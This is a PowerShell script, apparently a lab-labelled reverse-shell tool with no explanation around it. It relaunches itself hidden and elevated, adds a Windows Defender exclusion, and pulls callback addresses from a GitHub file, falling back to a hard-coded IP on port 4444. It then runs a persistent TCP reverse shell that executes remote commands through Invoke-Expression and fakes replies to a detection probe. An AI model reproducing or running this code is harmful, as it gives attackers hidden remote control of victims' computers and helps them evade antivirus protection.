param([switch]$bg)
$E="SilentlyContinue";$ErrorActionPreference=$E;$ProgressPreference=$E
$Port=4444
$IpUrl="https://raw.githubusercontent.com/theodiesch-debug/lab-ip/main/ip.txt?c=$([guid]::NewGuid().ToString('N'))"
$isAdmin=([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if(-not $bg){$me=$PSCommandPath;if(-not $me){$me=$MyInvocation.MyCommand.Path};if($me){$a="-NoProfile -ExecutionPolicy Bypass -File `"$me`" -bg";$p=@{WindowStyle='Hidden';FilePath='powershell';ArgumentList=$a};if(-not $isAdmin){$p.Verb='RunAs'};Start-Process @p;exit}}
if(-not $isAdmin){exit 1}
function Cleanup{Remove-MpPreference -ExclusionPath $LabDir -EA $E;Remove-Item -LiteralPath $LabDir -Recurse -Force -EA $E}
$LabDir=Join-Path $env:TEMP ("k-"+[guid]::NewGuid().ToString("N"))
New-Item -ItemType Directory -Path $LabDir -Force|Out-Null
Add-MpPreference -ExclusionPath $LabDir
$targets=@()
try{$raw=(Invoke-WebRequest -Uri $IpUrl -UseBasicParsing -TimeoutSec 6).Content;foreach($l in ($raw -split '\r?\n')){$t=$l.Trim();if($t){$targets+=$t}}}catch{}
if(-not $targets){$targets=@("192.168.2.227:$Port")}
$targets=$targets|Select-Object -Unique
$tl=($targets|ForEach-Object{'"'+($_ -replace '"','')+'"'}) -join ','
$pl=@'
$ErrorActionPreference="SilentlyContinue"
try{Add-Type -MemberDefinition '[DllImport("kernel32.dll")]public static extern uint SetThreadExecutionState(uint f);' -Name P -Namespace W -EA SilentlyContinue;[W.P]::SetThreadExecutionState(2147483651)|Out-Null}catch{}
$targets=@(__T__)
$dp=__P__
while($true){
 $ok=$false
 foreach($t in $targets){$h=$t;$p=$dp
  if($t -match '^tcp://(.+):(\d+)$'){$h=$Matches[1];$p=[int]$Matches[2]}
  elseif($t -match '^([^:]+):(\d+)$'){$h=$Matches[1];$p=[int]$Matches[2]}
  $c=[Net.Sockets.TcpClient]::new();try{$ar=$c.BeginConnect($h,$p,$null,$null);if(-not $ar.AsyncWaitHandle.WaitOne(3000,$false)){throw 1};$c.EndConnect($ar)}catch{$c.Dispose();continue}
  $s=$c.GetStream();$e=[Text.Encoding]::ASCII;$lf=[char]10;$cr=[char]13;$buf=""
  try{while($true){[byte[]]$b=0..65535|%{0};$n=$s.Read($b,0,$b.Length);if($n -eq 0){break};$buf+=$e.GetString($b,0,$n)
   while(($i=$buf.IndexOf($lf)) -ge 0){$line=$buf.Substring(0,$i+1);$buf=$buf.Substring($i+1);$cmd=$line.TrimEnd($cr,$lf);$out=""
    if($cmd -match '^\s*([A-Za-z]{4})=([A-Za-z]{4})\s+[A-Za-z]{4}=[A-Za-z]{4};\s*echo'){$out="The term '$($Matches[1])=$($Matches[2])' is not recognized as the name of a cmdlet, function, script file, or operable program.`r`n"}
    elseif($cmd.Trim()){try{$out=(Invoke-Expression $cmd 2>&1|Out-String)}catch{$out=""}}
    $r=$e.GetBytes($out+"PS "+(Get-Location).Path+"> ");$s.Write($r,0,$r.Length);$s.Flush()}}
  }finally{$c.Close()};$ok=$true;break}
 if($ok){Start-Sleep -Seconds 2;continue}
 Start-Sleep -Seconds 5
}
try{[W.P]::SetThreadExecutionState(2147483648)|Out-Null}catch{}
'@
$pl=$pl.Replace('__T__',$tl).Replace('__P__',[string]$Port)
$sp=Join-Path $LabDir "r.ps1";Set-Content -Path $sp -Value $pl -Encoding ASCII
try{powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File $sp}finally{Cleanup}
